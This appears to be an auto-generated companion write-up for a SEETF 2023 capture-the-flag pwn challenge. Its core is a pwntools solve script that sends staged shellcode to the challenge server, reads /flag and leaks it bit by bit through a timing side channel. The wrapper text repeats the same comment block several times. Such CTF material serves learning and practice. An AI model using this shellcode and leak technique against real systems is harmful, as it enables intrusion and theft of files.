# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-714FE6F52C90FD94`
> Repository: Social-Engineering-Experts/SEETF-2023-Public
> Original path: challs/pwn/SaaS/solve/solve.py
> Source: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/pwn/SaaS/solve/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** SEETF 2023 Public
**Difficulty:** 

## Description

# At this point rdi (first argument) is already set to 0. # Before entering our shellcode, rdx is already set to the address of our shellcode. # We can use this value as the 2nd argument to read. #    0x00005653ecfdc3ab :   mov    rax,QWORD PTR [rip+0x2cae]        # 0x5653ecfdf060  #    0x00005653ecfdc3b2 :   mov    rdx,rax #    0x00005653ecfdc3b5 :   mov    eax,0x0 #    0x00005653ecfdc3ba :   call   rdx # We don't have to modify the 3rd argument because rdx is large enough for our shellcode.

## Concept

# At this point rdi (first argument) is already set to 0. # Before entering our shellcode, rdx is already set to the address of our shellcode. # We can use this value as the 2nd argument to read. #    0x00005653ecfdc3ab :   mov    rax,QWORD PTR [rip+0x2cae]        # 0x5653ecfdf060  #    0x00005653ecfdc3b2 :   mov    rdx,rax #    0x00005653ecfdc3b5 :   mov    eax,0x0 #    0x00005653ecfdc3ba :   call   rdx # We don't have to modify the 3rd argument because rdx is large enough for our shellcode.

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

# At this point rdi (first argument) is already set to 0. # Before entering our shellcode, rdx is already set to the address of our shellcode. # We can use this value as the 2nd argument to read. #    0x00005653ecfdc3ab :   mov    rax,QWORD PTR [rip+0x2cae]        # 0x5653ecfdf060  #    0x00005653ecfdc3b2 :   mov    rdx,rax #    0x00005653ecfdc3b5 :   mov    eax,0x0 #    0x00005653ecfdc3ba :   call   rdx # We don't have to modify the 3rd argument because rdx is large enough for our shellcode.

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
from pwn import *
import time

def get_byte(offset):

    bin_str = ''

    for bit_offset in range(8):

        proc = remote('win.the.seetf.sg', 2002)

        # At this point rdi (first argument) is already set to 0.
        # Before entering our shellcode, rdx is already set to the address of our shellcode.
        # We can use this value as the 2nd argument to read.
        #    0x00005653ecfdc3ab :   mov    rax,QWORD PTR [rip+0x2cae]        # 0x5653ecfdf060 
        #    0x00005653ecfdc3b2 :   mov    rdx,rax
        #    0x00005653ecfdc3b5 :   mov    eax,0x0
        #    0x00005653ecfdc3ba :   call   rdx
        # We don't have to modify the 3rd argument because rdx is large enough for our shellcode.

        stage1 = asm(f"""
        xor edi, edi
        mov esi, edx
        syscall
        """, arch='amd64')

        proc.send(stage1)

        stage2 = asm(("""
        .rept 0x6
        nop
        .endr
        """ 
            + shellcraft.amd64.linux.open('/flag')
            + shellcraft.amd64.linux.read('rax', 'rsp', 0x100)
            + f"""
            xor r11, r11
            xor rax, rax
            mov al, [rsp+{offset}]
            shr al, {bit_offset}
            shl al, 7
            shr al, 7
        loop:
            cmp rax, r11
            je end
            jmp loop
        end:
        """
        ), arch='amd64')

        proc.send(stage2)
        start = time.time()
        proc.recvall(timeout=1).decode()
        now = time.time()

        if (now - start) > 1:
            bin_str += '1'
        else:
            bin_str += '0'

    byte = int(bin_str[::-1], 2)

    return byte

flag = ''

for i in range(50):
    print(f'[+] Getting byte {i}...')
    b = chr(get_byte(i))
    flag += b

    print(flag)

    if b == '}':
        break
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `Social-Engineering-Experts/SEETF-2023-Public`
- Path: `challs/pwn/SaaS/solve/solve.py`
- Commit: `2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/pwn/SaaS/solve/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
